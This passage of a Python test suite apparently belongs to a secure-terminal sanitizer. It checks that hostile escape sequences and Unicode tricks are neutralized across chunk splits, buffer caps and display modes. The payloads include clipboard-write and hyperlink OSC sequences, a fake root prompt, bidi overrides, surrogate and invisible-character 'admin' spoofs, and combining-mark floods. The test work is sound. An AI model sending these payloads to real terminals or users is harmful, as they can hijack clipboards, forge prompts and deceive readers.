# --- BYPASS: a payload split so no single read contains the pattern ------------
# The renderer is stateless per chunk; the escape carry is what makes it whole.
# Split every hostile sequence at EVERY byte boundary and drive it the way the
# widget does (feed_chunk_carry, then the cell model with persisted state): the
# result must equal the unsplit render. A split that leaks is invisible to any
# test that only ever feeds a whole sequence.
_SPLIT_PAYLOADS = (
    '\x1b[2J', '\x1b[?1049h', '\x1b]0;pwned\x07', '\x1b]52;c;cGF5\x07',
    '\x1b]8;;http://evil\x1b\\link\x1b]8;;\x1b\\', '\x1bP+q544e\x1b\\',
    '\x1b_Gf=100;payload\x1b\\', '\x1b(0', '\x1bc', '\x1b#8', '\x1b[>4;2m',
    '\x1b[6n', '\x1b[c', '\x1b^msg\x1b\\', '\x1bX sos \x1b\\',
)
_SPLIT_BAD = []
for _p in _SPLIT_PAYLOADS:
    _raw = 'A' + _p + 'B'
    _want = _cells_render(_raw)
    for _cut in range(1, len(_raw)):
        _carry, _drop, _cells, _col, _sgr = '', '', [], 0, {}
        _acc_comp, _acc_wraps = [], []
        for _chunk in (_raw[:_cut], _raw[_cut:]):
            _text, _carry, _drop, _ = S.feed_chunk_carry(_chunk, _carry, _drop)
            _c, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits(
                _cells, _col, _sgr, _text)
            _acc_comp.extend(_c)
            _acc_wraps.extend(_w)
        _runs, _ = S.cells_to_runs(_acc_comp, _cells, 'detail', False,
                                   wraps=_acc_wraps)
        _got = ''.join(t for t, _k in _runs)
        if _got != _want or _carry:
            _SPLIT_BAD.append((_p, _cut, _got, _carry))
eq(_SPLIT_BAD, [],
   'a hostile sequence split at any byte renders like the unsplit one, carry drained')

# Three-way split: the MIDDLE chunk holds neither introducer nor terminator, so
# nothing but the carry can hold the state across two boundaries at once. Run it
# over the whole hostile payload set (an OSC alone left the DCS/APC/SOS/PM
# terminator states, the ST-terminated forms, and the sequences with no
# terminator at all untested) at every pair of cut points, against the unsplit
# render as the oracle. Payloads carrying a marker word also assert it never
# reaches the display, so a "renders the same" pass cannot hide both sides
# leaking identically.
_BAD3 = []
_LEAK3 = []
for _p in ('\x1b]0;pwned\x07', '\x1b]0;pwned\x1b\\', '\x1b]52;c;cGF5\x07',
           '\x1bP+q544e\x1b\\', '\x1b_Gf=100;pwned\x1b\\', '\x1b^pwned\x1b\\',
           '\x1bX pwned \x1b\\', '\x1b]8;;http://evil\x1b\\link\x1b]8;;\x1b\\',
           '\x1b[31;1m', '\x1b[?1049h', '\x1b[2J', '\x1b(0', '\x1b#8', '\x1bNx',
           '\x1b[>4;2m', '\x1b[6n'):
    _raw = 'A' + _p + 'B'
    _want = _cells_render(_raw)
    for _ci in range(1, len(_raw) - 1):
        for _j in range(_ci + 1, len(_raw)):
            _carry, _drop, _cells, _col, _sgr = '', '', [], 0, {}
            _acc = []
            for _chunk in (_raw[:_ci], _raw[_ci:_j], _raw[_j:]):
                _text, _carry, _drop, _ = S.feed_chunk_carry(_chunk, _carry, _drop)
                _c, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits(
                    _cells, _col, _sgr, _text)
                _acc.extend(_c)
            _runs, _ = S.cells_to_runs(_acc, _cells, 'detail', False)
            _got = ''.join(t for t, _k in _runs)
            if _got != _want or _carry:
                _BAD3.append((_p, _ci, _j, _got, _want, _carry))
            if 'pwned' in _got or '\x1b' in _got:
                _LEAK3.append((_p, _ci, _j, _got))
eq(_BAD3[:4], [],
   'every hostile sequence split three ways renders like the unsplit one, carry drained')
eq(_LEAK3[:4], [],
   'a three-way split never spills an escape or an OSC payload onto the display')
# The concrete leak the sweep above generalizes, named so a failure is legible:
# SS2/SS3 is ESC N/O plus the ONE byte it shifts. ANSI_RE consumes all three, so
# a chunk ending on the introducer must be CARRIED -- otherwise the introducer is
# stripped alone and the shifted byte renders as literal text on the next chunk.
for _ss in ('N', 'O'):
    _t1, _c1, _d1, _ = S.feed_chunk_carry('A\x1b' + _ss, '', '')
    eq(_c1, '\x1b' + _ss,
       'a chunk ending on the SS2/SS3 introducer (ESC %s) is carried' % _ss)
    _t2, _c2, _d2, _ = S.feed_chunk_carry('xB', _c1, _d1)
    eq(_cells_render(_t1) + _cells_render(_t2), 'AB',
       'the byte SS2/SS3 (ESC %s) shifts does not leak across a read boundary' % _ss)
    eq(_c2, '', 'the SS2/SS3 carry is drained once its shifted byte arrives')

# --- BYPASS: the retained-buffer CAP must not cut a sequence in half -----------
# The widget bounds the retained raw output (_raw) and the mode-switch re-render
# tail by keeping the LAST N characters. A plain slice can land INSIDE a sequence;
# the surviving remainder has no introducer, so the line renderer prints it as
# literal text ("31mHELLO" out of a halved SGR) and pyte mis-parses it when the
# grid is seeded from _raw -- i.e. the cap that exists to bound a flood becomes an
# escape leak of its own, reachable by simply flooding past the cap.
_CUT_BAD = []
for _p in _SPLIT_PAYLOADS + ('\x1b[31m', '\x1b[0m'):
    _buf = 'HEAD' + _p + 'TAILTEXT'
    _whole = _cells_render(_buf)
    for _keep in range(1, len(_buf) + 2):
        _tail = S.tail_from_escape_boundary(_buf, _keep)
        _shown = _cells_render(_tail)
        if len(_tail) > _keep:
            _CUT_BAD.append(('over the cap', _p, _keep, _tail))
        elif not _buf.endswith(_tail):
            _CUT_BAD.append(('not a tail of the buffer', _p, _keep, _tail))
        elif '\x1b' in _shown or 'pwned' in _shown or 'evil' in _shown:
            _CUT_BAD.append(('leaked', _p, _keep, _shown))
        elif not _whole.endswith(_shown):
            # cutting may DROP earlier output; it may never invent any. A cut
            # through a sequence invents exactly the sequence's own bytes.
            _CUT_BAD.append(('invented output', _p, _keep, _shown))
eq(_CUT_BAD[:4], [],
   'capping the retained buffer cuts at an escape boundary, never mid-sequence')
eq(S.tail_from_escape_boundary('abc', 0), '', 'a zero cap keeps nothing')
eq(S.tail_from_escape_boundary('abc', 99), 'abc', 'a cap above the length is a no-op')
eq(S.tail_from_escape_boundary('\x1b]0;pwned\x07', 6), '',
   'a cut inside an unterminated-to-the-left OSC drops the whole remainder')

# --- REGRESSION: the caret offset is counted in DOCUMENT units, not code points -
# cells_display_col / cells_to_runs' prefix are ADDED to a Qt block position, and
# a Qt document counts UTF-16 units: a non-BMP character is ONE Python character
# but TWO document positions. Counting code points put the caret one place too far
# left for every astral character before it (Show mode passes emoji through).
eq(S.display_len('abc'), 3, 'ASCII counts one unit per character')
eq(S.display_len('e\u0301'), 2, 'a combining mark is its own document position')
eq(S.display_len('\U0001f600'), 2, 'an astral character is TWO document positions')
_ASTRAL_CELLS = [('\U0001f600', ()), ('X', ())]
eq(S.cells_display_col(_ASTRAL_CELLS, 2, 'show'), 3,
   'the caret offset past an astral glyph counts both of its document units')
eq(S.cells_display_col(_ASTRAL_CELLS, 2, 'box'), 2,
   'a neutralized astral character is one box, so one document unit')
eq(S.cells_display_col([('e', ()), ('\u0301', ())], 2, 'show'), 2,
   'a combining mark still advances the caret by its own document position')
# A Zalgo run (> _ZALGO_MARK_MAX combining marks on one base) collapses to ONE box in show
# mode, so a caret parked INSIDE the run must resolve to that box, not count each mark. The
# runs are identified from the FULL cells, so a `col` that cuts the run mid-way still
# collapses -- the old code collapsed only cells[:col], leaving a <=cap prefix un-collapsed
# and the caret adrift by one offset per un-collapsed mark.
_zalgo_cells = [('a', ())] + [(chr(0x0301), ())] * 12 + [('Z', ())]   # 12 marks (> the cap of 8)
_box_off = S.cells_display_col(_zalgo_cells, 13, 'show')            # caret past the whole run
eq(_box_off, S.display_len(S.BOX),
   'a >cap Zalgo run collapses to one box: the caret past it is one box-width in')
eq(S.cells_display_col(_zalgo_cells, 5, 'show'), _box_off,
   'a caret INSIDE a >cap Zalgo run resolves to the box edge, not one offset per mark')
eq(S.cells_display_col(_zalgo_cells, len(_zalgo_cells), 'show'),
   _box_off + S.display_len('Z'),
   'text after a collapsed Zalgo run sits just past the single box')
# a caret INSIDE an ordinary (<=cap) base+mark cluster stops at its logical column, not the
# cluster end -- the un-collapsed run is walked cell by cell up to `col`.
eq(S.cells_display_col([('e', ()), (chr(0x0301), ())], 1, 'show'), 1,
   'a caret between a base and its lone combining mark sits just past the base')

# --- BYPASS: encoding tricks that reconstitute after the boundary --------------
# The live stream uses an incremental UTF-8 decoder, so a multi-byte character
# arrives in pieces. Two distinct hazards: (a) a dangerous character that
# RECONSTITUTES across the split must still be neutralized -- the guard runs on
# the decoded text, so a fragment that looked harmless must not stay harmless;
# (b) an OVERLONG or surrogate encoding must never decode to its target at all.
import codecs                                                        # noqa: E402
import inspect                                                       # noqa: E402
import secure_terminal.cli as _cli                                   # noqa: E402


def _stream_render(chunks, mode='detail'):
    """Decode byte chunks the way the widget does and render through the cells."""
    dec = codecs.getincrementaldecoder('utf-8')('replace')
    carry, drop, col = '', '', 0
    cells: list[tuple[str, object]] = []
    sgr: dict[str, object] = {}
    comp = []
    for i, blob in enumerate(chunks):
        text = dec.decode(blob, i == len(chunks) - 1)
        text, carry, drop, _ = S.feed_chunk_carry(text, carry, drop)
        c, cells, col, sgr, _w, _rp6 = S.feed_line_edits(cells, col, sgr, text)
        comp.extend(c)
    runs, _ = S.cells_to_runs(comp, cells, mode, False)
    return ''.join(t for t, _k in runs)


# The assertions below hold because the decoder REJECTS a malformed encoding
# rather than repairing it. That is a product choice, not a law of Python, so pin
# it: an error policy that passes bytes through ('surrogateescape') or preserves
# lone surrogates ('surrogatepass') would reconstitute exactly what the sweep
# below forbids, in both ingest paths.
import secure_terminal.terminal as _tmod                            # noqa: E402
for _mod in (_cli, _tmod):
    _src = inspect.getsource(_mod)
    ok("getincrementaldecoder('utf-8')('replace')" in _src,
       '%s decodes the child stream with the strict replace policy'
       % _mod.__name__)

_RLO = chr(0x202E).encode('utf-8')                  # E2 80 AE, the bidi override
for _cut in (1, 2):
    _out = _stream_render([b'A' + _RLO[:_cut], _RLO[_cut:] + b'B'])
    ok(chr(0x202E) not in _out,
       'a bidi override split across reads is still neutralized (cut %d)' % _cut)
    eq(_out, 'A<U+202E RIGHT-TO-LEFT OVERRIDE>B',
       'the reconstituted override is MARKED, not silently dropped (cut %d)' % _cut)

# Overlong / CESU-8 SMUGGLING, asserted where the product actually decides it.
# Asserting "the overlong bytes never decode to '.'" over the byte stream only
# re-tests CPython's UTF-8 decoder: no product change can make it true or false,
# because CPython rejects an overlong form in C and ships no lenient variant to
# swap in. The product's own decision is what happens to a surrogate or an astral
# code point ONCE IT IS IN A str -- which is where a CESU-8 pair, a JSON \\uD83D
# escape or a surrogatepass decode would deliver it -- so pin THAT, in every mode
# and on every text that leaves the widget. Mutating render_output's Show branch
# to trust cp >= 0x80 without str.isprintable() turns each of these red.
_SMUGGLED = ('\ud83d', '\udc00', '\ud83d\ude00', 'ad\ud800min')
for _sm in _SMUGGLED:
    for _mode in S.DISPLAY_MODES:
        _out = S.render_output(_sm, _mode)
        ok(not any(0xD800 <= ord(c) <= 0xDFFF for c in _out),
           'render_output never displays a surrogate (%r, mode %s)' % (_sm, _mode))
        ok('\U0001f600' not in _out,
           'a surrogate PAIR is never reassembled into its astral character '
           '(%r, mode %s)' % (_sm, _mode))
for _sm in ('\ud83d', '\udc00', '\ud800'):
    for _mode in S.DISPLAY_MODES:
        eq(S.tui_cell(_sm, _mode), S.BOX,
           'a TUI grid cell holding a surrogate is the box placeholder '
           '(%r, mode %s)' % (_sm, _mode))
eq(S.render_output('ad\ud800min', 'show'), 'ad_min',
   'a surrogate cannot hide inside a word in Show mode (no fake "admin")')
for _fn in ('sanitize_title', 'sanitize_clipboard', 'sanitize_clipboard_unicode',
            'sanitize_paste', 'sanitize_paste_unicode'):
    _got = getattr(S, _fn)('a\ud83d\ude00b')
    ok(not any(0xD800 <= ord(c) <= 0xDFFF for c in _got),
       '%s strips a surrogate on the way out of the widget' % _fn)
    ok('\U0001f600' not in _got,
       '%s does not reassemble a surrogate pair on the way out' % _fn)

# A truncated multi-byte tail at end of stream must not hold a partial character
# back forever, nor emit the raw bytes.
_out = _stream_render([b'A' + _RLO[:2]])
ok(chr(0x202E) not in _out and '\x1b' not in _out,
   'a truncated multi-byte tail neither reconstitutes nor leaks raw bytes')

# ==============================================================================
# CLASHES -- two behaviours that are individually right and disagree together.
# ==============================================================================

# --- CLASH: the TUI cell sanitizer vs the CLI renderer ------------------------
# Both implement the same policy over the same display modes, in different code
# (tui_cell for the pyte grid, render_output for the line model). Where they
# disagree, a payload is safe in one mode and unsafe in the other -- which is a
# bypass by mode switch, not by defeating either guard. Sweep every code point
# rather than a hand-picked list: the divergence that shipped (the
# default-ignorable invisibles, e.g. "ad<U+3164>min" reading as "admin") was in
# exactly the class a hand-picked list keeps forgetting.
# 0x07-0x0D are excluded: render_output resolves them as bell/cursor controls,
# while a TUI grid never stores one in a cell, so they diverge by design.
# U+25A1 is excluded because it IS the placeholder: a neutralized cell and a
# genuine box character produce the same output, so "kept" is unobservable there
# by construction (the widget maps the box back to '_' on export for that reason).
#
# The per-mode policy of the CLI renderer ITSELF rides this same sweep rather
# than a second, narrower loop of hand-picked code points: the modes differ in
# HOW they mark -- box, glyph, badge -- never in WHAT they let through unmarked,
# so a code point safe in one mode and dangerous in another is a bypass reachable
# from the View menu.
_STREAM_CONTROLS = frozenset((0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x0D, ord(S.BOX)))
# EXHAUSTIVE over every Unicode scalar value. The single-code-point neutralization
# invariant is decidable per code point, so this sweep is not a sample of interesting
# ranges -- it is EVERY one of the ~1.1M scalar values, making the property a proof for
# length-1 input rather than a spot check. Excluded: the stream controls the transport
# layer owns (tested in test_cli.py), and the surrogate block D800..DFFF -- not a scalar
# value, and unreachable as a UTF-8-decoded character on a real terminal.
_SWEEP = [c for c in range(0x00, 0x110000)
          if c not in _STREAM_CONTROLS and not (0xD800 <= c <= 0xDFFF)]
_DIVERGE = []
_NOT_ONE_UNIT = []
_MODE_BAD = []
for _cp in _SWEEP:
    _ch = chr(_cp)
    _passed = [m for m in S.DISPLAY_MODES if S.render_output(_ch, m) == _ch]
    if not 0x20 <= _cp <= 0x7E:
        # 'show' is the ONE mode allowed to pass a printable non-ASCII glyph;
        # nothing may pass in box/reveal/detail, and nothing invisible anywhere.
        if any(m != 'show' for m in _passed):
            _MODE_BAD.append((_cp, _passed))
        elif _passed and S.is_invisible(_ch):
            # is_invisible, not is_default_ignorable: also catches the printable-but-inkless
            # blank glyphs (U+2800, U+FFFC) that show nothing yet are not Default_Ignorable.
            _MODE_BAD.append((_cp, _passed))
    for _mode in S.DISPLAY_MODES:
        _t = S.tui_cell(_ch, _mode)
        _keeps_tui = (_t == _ch)
        # a neutralized cell is one column: the box placeholder, or -- in show, for
        # a non-ASCII space (task #36) -- the distinct SPACE_MARK. Both are a single
        # display unit, so the grid and the neutralization hold.
        if not _keeps_tui and _t not in (S.BOX, S.SPACE_MARK):
            _NOT_ONE_UNIT.append((_cp, _mode, _t))
        # SPACE_MARK as a NEUTRALIZATION output (the cell was NOT kept as itself)
        # may arise ONLY in show and ONLY for a non-ASCII space; a strict mode or a
        # non-space code point must never neutralize to it. (A program that literally
        # prints U+2423 is kept as itself in show -- _keeps_tui -- which is fine.)
        if (not _keeps_tui and _t == S.SPACE_MARK
                and not (_mode == 'show' and S.is_space_separator(_cp))):
            _NOT_ONE_UNIT.append((_cp, _mode, _t))
        if _mode in ('box', 'show'):
            # same policy, two implementations: they must agree exactly
            if _keeps_tui != (_mode in _passed):
                _DIVERGE.append((_cp, _mode))
        elif _keeps_tui and not 0x20 <= _cp <= 0x7E:
            # reveal/detail cannot fit a multi-column badge in a grid cell, so a
            # TUI cell there may keep printable ASCII and nothing else
            _DIVERGE.append((_cp, _mode))
eq(_MODE_BAD[:8], [],
   'only show passes a glyph, and no mode passes an invisible unmarked')
eq(_DIVERGE[:8], [],
   'tui_cell and render_output neutralize the same code points in box/show')
eq(_NOT_ONE_UNIT[:8], [],
   'a neutralized TUI cell is always one column: the box, or SPACE_MARK for a '
   'non-ASCII space in show')

# The concrete spoof the sweep generalizes, named so a failure is legible.
for _inv in (0x3164, 0x115F, 0xFE0F, 0x034F, 0x180B, 0xE0100, 0x17B4, 0xFFA0):
    eq(''.join(S.tui_cell(c, 'show') for c in 'ad' + chr(_inv) + 'min'),
       'ad' + S.BOX + 'min',
       'TUI show marks the invisible in "ad<U+%04X>min" (no fake "admin")' % _inv)

# --- BYPASS: the combining-mark (Zalgo) cap must not be CLI-only --------------
# feed_line_edits bounds a mark run at _COMBINING_RUN_MAX because the text engine
# reshapes one huge grapheme cluster in O(n^2). pyte merges marks into the
# PRECEDING cell's data, so a TUI cell arrives as one long string -- an uncapped
# tui_cell lets the same flood through by the mode switch alone, with the DoS
# intact. sanitize.py's own comment claims the cap covers both models, so this
# also pins the comment to the code.
_ZALGO = 'a' + chr(0x0301) * 20000
_cmp, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits([], 0, {}, _ZALGO)
ok(len(_cells) <= S._COMBINING_RUN_MAX + 1,
   'the CLI cell model caps a combining-mark flood')
ok(len(S.tui_cell(_ZALGO, 'show')) <= S._COMBINING_RUN_MAX + 1,
   'the TUI cell caps the SAME flood (the cap is not CLI-only)')
for _mode in S.DISPLAY_MODES:
    ok(len(S.tui_cell(_ZALGO, _mode)) <= S._COMBINING_RUN_MAX + 1,
       'the TUI combining cap holds in %s mode' % _mode)
# a conformant cluster (well under the stream-safe limit) is untouched
eq(S.tui_cell('e' + chr(0x0301), 'show'), 'e' + chr(0x0301),
   'an ordinary decomposed grapheme survives the TUI cap intact')

# --- BYPASS: the CLI wrapper must carry a split escape, like the widget --------
# feed_chunk_carry documents itself as the CLI-mode incremental escape handler.
# Rendering each os.read() chunk independently loses the introducer, so the
# sequence's REMAINDER prints as text onto the real outer terminal -- carriage
# return included, which repaints the current line into a fake prompt. No escape
# byte survives, so an ESC-only assertion on the whole payload cannot see it.
_WHOLE = '\x1b]0;\rroot@host:~# sudo -S \x07OK\n'
_CHUNK_BAD = []
_LEAK_BAD = []
for _cut in range(1, len(_WHOLE)):
    _carry, _drop, _parts = '', '', []
    for _chunk in (_WHOLE[:_cut], _WHOLE[_cut:]):
        _text, _carry, _drop, _ = S.feed_chunk_carry(_chunk, _carry, _drop)
        _parts.append(S.render_output(_text, 'box'))
    if ''.join(_parts) != S.render_output(_WHOLE, 'box') or _carry:
        _CHUNK_BAD.append(_cut)
    # The anti-leak check must run at EVERY cut, not once after the loop on the
    # last cut's _parts -- a leak at any earlier split would otherwise be invisible.
    if 'root@host' in ''.join(_parts):
        _LEAK_BAD.append(_cut)
eq(_CHUNK_BAD, [],
   'chunked CLI rendering with the carry equals whole-text rendering at every cut')
eq(_LEAK_BAD, [],
   'a split OSC never spills a fake prompt onto the outer terminal (at ANY cut)')
# (that the CLI wrapper's own read loop wires the carry up is proved
# BEHAVIOURALLY in test_cli.py, by splitting a sequence across two real pty reads
# -- a source grep for the call could not tell a wired call from a dead one.)

# --- CLASH: the paste review and the display marking must agree on the class ---
# Two guards name the risk of the same character: classify_paste writes the
# warning text ("2 bidirectional controls"), marking_class picks the on-screen
# risk colour. When they disagree the user is told one thing and shown another --
# and the understating one is the warning, which is the one they act on.
# U+061C was bidi to the display and merely "invisible" to the paste review.
_CLASS_MAP = {
    'bidi': 'bidirectional control', 'control': 'control character',
    'invisible': 'invisible character', 'confusable': 'non-ASCII character',
    'combining': 'non-ASCII character', 'nonascii': 'non-ASCII character',
}
_CLASS_BAD = []
for _cp in range(0x00, 0x110000):         # EXHAUSTIVE, same as the neutralization sweep
    if 0xD800 <= _cp <= 0xDFFF:
        continue                          # surrogate block: not a scalar value
    if _cp in (0x09, 0x0A, 0x0D) or 0x20 <= _cp <= 0x7E:
        continue                          # plain ASCII: neither guard reports it
    _ch = chr(_cp)
    _named = S.classify_paste(_ch)
    _want = _CLASS_MAP[S.marking_class(_cp)]
    if [(_want, 1)] != _named:
        _CLASS_BAD.append((_cp, _named, _want))
eq(_CLASS_BAD[:8], [],
   'classify_paste and marking_class name the same risk class for every char')
# the named regressions, spelled out
eq(S.classify_paste(chr(0x061C)), [('bidirectional control', 1)],
   'the Arabic letter mark is reported as a bidi control, not merely invisible')
eq(S.marking_class(0x2062), 'invisible',
   'an invisible math operator is coloured invisible, not plain non-ASCII')
eq(S.marking_class(0x00AD), 'invisible', 'a soft hyphen is coloured invisible')
eq(S.marking_class(0x3164), 'invisible', 'the Hangul filler is coloured invisible')
eq(S.marking_class(0x0430), 'confusable',
   'a homoglyph keeps its confusable class (the sweep must not flatten it)')

# --- CLASH: overlapping escape handlers must claim the SAME bytes -------------
# feed_line_edits dispatches a CSI to the line-edit handler when line_edits is on
# and to the generic stripper when it is off. If the two matched DIFFERENT spans,
# turning the setting off would leave a tail of the sequence on screen -- the
# append-only promise broken by the very switch that is supposed to harden it.
_SPAN_BAD = []
for _op in 'CDGK':
    for _param in ('', '0', '1', '2', '9', '99', '9' * 8, '9' * 5000):
        _seq = '\x1b[' + _param + _op
        _generic = S.ANSI_RE.match(_seq)
        _lineop = S._LINE_CSI_RE.match(_seq)
        if _generic is None or _lineop is None or _generic.end() != _lineop.end():
            _SPAN_BAD.append(_seq[:16])
for _param in ('', '0', '1;31', '38;5;196', '38;2;1;2;3'):
    _seq = '\x1b[' + _param + 'm'
    _generic = S.ANSI_RE.match(_seq)
    _sgr_m = S._SGR_ONLY_RE.match(_seq)
    if _generic is None or _sgr_m is None or _generic.end() != _sgr_m.end():
        _SPAN_BAD.append(_seq)
eq(_SPAN_BAD, [],
   'the line-edit / SGR handlers and the generic stripper consume identical spans')

# --- CLASH: the line_edits setting changed at RUNTIME, mid-stream -------------
# The cell buffer PERSISTS across the flip, so the two settings meet on one line.
# Turning the setting off must make the already-honoured ops inert without
# corrupting the state they built, and without leaking the bytes it now ignores.
_comp, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits([], 0, {}, 'hello\x1b[3G', 0, 'full')
eq((''.join(c for c, _k in _cells), _col), ('hello', 2),
   'full: CSI G moves the cursor')
# flip to read-safe mid-line: the same op must now do nothing, and print nothing
_c2, _cells2, _col2, _sgr2, _w2, _rp6 = S.feed_line_edits(
    _cells, _col, _sgr, '\x1b[1G\x1b[K\x1b[5C', 0, 'read-safe')
eq((''.join(c for c, _k in _cells2), _col2), ('hello', 2),
   'read-safe mid-stream: CSI G/K/C neither move, erase nor pad')
eq(_cells_render('\x1b[1G\x1b[K\x1b[5C', 'detail', line_editing='read-safe'), '',
   'read-safe displays nothing for the ops it stopped honouring')
# ...and flipping back to full restores them against the SAME buffer
_c3, _cells3, _col3, _sgr3, _w3, _rp6 = S.feed_line_edits(
    _cells2, _col2, _sgr2, '\x1b[1GH', 0, 'full')
eq(''.join(c for c, _k in _cells3), 'Hello',
   'full again: the ops act again on the buffer built while read-safe')
# the cursor must stay inside the buffer across every flip (an out-of-range col
# would index past the cells on the next write)
ok(0 <= _col3 <= len(_cells3), 'the cursor stays within the cell buffer across flips')

# A CSI split across the read that carries the flip: the head arrives under one
# setting and the tail under the other. Neither half may reach the screen.
for _cut in range(1, 5):
    _seq = '\x1b[2K'
    _carry, _drop = '', ''
    _cells, _col, _sgr = [('x', ())], 1, {}
    _text, _carry, _drop, _ = S.feed_chunk_carry(_seq[:_cut], _carry, _drop)
    _c, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits(
        _cells, _col, _sgr, _text, 0, 'full')
    _text, _carry, _drop, _ = S.feed_chunk_carry(_seq[_cut:], _carry, _drop)
    _c, _cells, _col, _sgr, _w, _rp6 = S.feed_line_edits(
        _cells, _col, _sgr, _text, 0, 'read-safe')
    ok(all(c not in '\x1b[2K' or c == 'x' for c, _k in _cells),
       'a CSI split across a line_editing flip leaks no byte (cut %d)' % _cut)
    eq(_carry, '', 'the carry is drained after the split CSI completes (cut %d)' % _cut)

# --- BYPASS: the grapheme-cluster flood cap -----------------------------------
# The cap exists because the text engine reshapes ONE cluster in O(n^2), so a base
# plus thousands of extenders freezes the render. Keying it on the general
# category missed 158 code points that extend a cluster anyway -- U+200C/U+200D,
# the halfwidth katakana sound marks, Thai SARA AM, the emoji modifiers -- each
# good for a 5001-code-point cluster.
#
# The oracle is UAX #29 via regex \X, applied to the RENDERED output: it answers
# "how long is the longest cluster a user's text engine must reshape", which is
# the actual invariant, rather than re-asking the product's own predicate.
import regex as _regex_cl                                # noqa: E402

_CAP = S._COMBINING_RUN_MAX


def _longest_cluster(text):
    return max((len(c) for c in _regex_cl.findall(r'\X', text)), default=0)


def _render_cells(raw, mode='show'):
    _comp, _cells, _col, _sgr, _wraps, _rp6 = S.feed_line_edits([], 0, {}, raw)
    _runs, _ = S.cells_to_runs(_comp, _cells, mode, True, wraps=_wraps)
    return ''.join(t for t, _k in _runs)


# One representative per failure mode: a classic combining mark (category M, the
# only case the old predicate caught), a spacing mark, an enclosing mark, and four
# extenders that are NOT category M.
_CLUSTER_CPS = (0x0301, 0x0903, 0x20E3, 0x1F3FB, 0xFF9E, 0x0E33, 0x200D)
_CLUSTER_BAD = []
for _cp in _CLUSTER_CPS:
    _out = _render_cells('a' + chr(_cp) * 5000)
    if _longest_cluster(_out) > _CAP + 1:
        _CLUSTER_BAD.append(('U+%04X' % _cp, _longest_cluster(_out)))
eq(_CLUSTER_BAD, [],
   'no extender builds a cluster past the cap in the rendered cell model')

# The CELL-MODEL cap must not fire on conformant text: UAX #15 allows up to 30 marks per
# base, so a 20-mark cluster survives feed_line_edits intact (a cap that ate real decomposed
# text would pass the flood assertion above while being wrong). SHOW-mode DISPLAY, separately,
# boxes a > _ZALGO_MARK_MAX cluster as a Zalgo attack (a strong full-cell tint); <= the
# threshold stays shown.
_ok_run = 'a' + chr(0x0301) * 20
_zc, _zcells, _zcol, _zsgr, _zw, _rp6 = S.feed_line_edits([], 0, {}, _ok_run)
eq(sum(1 for c, _ in _zcells if c == chr(0x0301)), 20,
   'the cell-model cap does not truncate a conformant 20-mark cluster')
eq(_render_cells(_ok_run).count(chr(0x0301)), 0,
   'a 20-mark Zalgo cluster is boxed (not shown) in show-mode display')
ok(S.BOX in _render_cells(_ok_run),
   'the boxed Zalgo cluster shows the box placeholder in the line model')
# a light stack (<= the threshold, e.g. Masoretic-Hebrew depth) stays SHOWN
_light = 'a' + chr(0x0301) * S._ZALGO_MARK_MAX
eq(_render_cells(_light).count(chr(0x0301)), S._ZALGO_MARK_MAX,
   'a combining stack at or below the Zalgo threshold is still shown (legit decomposed text)')
eq(S.tui_cell('a' + chr(0x0301) * (S._ZALGO_MARK_MAX + 1), 'show'), S.BOX,
   'the TUI grid also boxes a Zalgo cell above the threshold in show')
eq(S.tui_cell('a' + chr(0x0301) * S._ZALGO_MARK_MAX, 'show'),
   'a' + chr(0x0301) * S._ZALGO_MARK_MAX,
   'the TUI grid keeps a stack at/below the threshold shown')
# caret alignment (ai-review): cells_display_col collapses a Zalgo run to ONE box exactly as
# cells_to_runs renders it, so the caret does not drift past text following a Zalgo cluster.
_zcaret = [('a', None)] + [(chr(0x0301), None)] * (S._ZALGO_MARK_MAX + 1) + [('b', None)]
eq(S.cells_display_col(_zcaret, len(_zcaret), 'show'), 2,
   'cells_display_col counts a boxed Zalgo cluster as ONE column (caret stays aligned)')
_lcaret = [('a', None)] + [(chr(0x0301), None)] * S._ZALGO_MARK_MAX
eq(S.cells_display_col(_lcaret, len(_lcaret), 'show'), 1 + S._ZALGO_MARK_MAX,
   'a shown (<= threshold) combining stack keeps each mark offset for the caret')
# a wide (CJK) base is NOT collapsed (a one-column box would shrink a two-column base)
eq(len([c for c, _ in S._collapse_zalgo_runs(
        [(chr(0x4E2D), None)] + [(chr(0x0301), None)] * (S._ZALGO_MARK_MAX + 1))]),
   S._ZALGO_MARK_MAX + 2,
   'a Zalgo run on a wide (East-Asian) base is left un-collapsed (no caret/width desync)')

# The predicate must agree with \X over the WHOLE range, not just the samples --
# this is what would have caught the original hole on the day it was written.
_MISSED = [cp for cp in range(0x300, 0x110000)
           if (len(_regex_cl.findall(r'\X', 'a' + chr(cp))) == 1)
           != bool(S._is_mark(chr(cp)))]
eq(_MISSED[:8], [],
   'the cluster-extension predicate agrees with UAX #29 at every code point')
# ...and the callers' ord(ch) < 0x0300 fast-reject is only sound if nothing below
# that extends a cluster. Asserted, not assumed.
_LOW = [cp for cp in range(0x20, 0x300)
        if len(_regex_cl.findall(r'\X', 'a' + chr(cp))) == 1]
eq(_LOW, [], 'no code point below U+0300 extends a cluster (fast-reject is sound)')

# --- secure-terminal-sigreport: prints received signals, survives SIGTERM ------
# The diagnostic target for the Terminate button: it must print each signal and keep
# running through SIGTERM (so the 2s-later SIGKILL escalation is observable), and exit
# cleanly on SIGQUIT.
import os as _os5              # noqa: E402
import signal as _sig5        # noqa: E402
import subprocess as _sp5     # noqa: E402
# S.__file__ is <repo>/usr/lib/python3/dist-packages/secure_terminal/sanitize.py -> up 5 to <repo>.
_repo5 = _os5.environ.get('SECURE_TERMINAL_REPO') or _os5.path.abspath(
    _os5.path.join(_os5.path.dirname(S.__file__), '..', '..', '..', '..', '..'))
_sr_bin = _os5.path.join(_repo5, 'usr', 'bin', 'secure-terminal-sigreport')
ok(_os5.access(_sr_bin, _os5.X_OK), 'secure-terminal-sigreport is installed and executable')
_srp = _sp5.Popen([_sr_bin], stdout=_sp5.PIPE, stderr=_sp5.STDOUT, text=True)
assert _srp.stdout is not None                   # stdout=PIPE -> never None
try:
    ok('ready' in _srp.stdout.readline(), 'sigreport announces it is ready')
    _srp.send_signal(_sig5.SIGTERM)
    _sr_line = _srp.stdout.readline()
    ok('received SIGTERM (15)' in _sr_line,
       'sigreport prints the received SIGTERM: %r' % _sr_line)
    ok(_srp.poll() is None,
       'sigreport keeps running after SIGTERM (the SIGKILL escalation stays observable)')
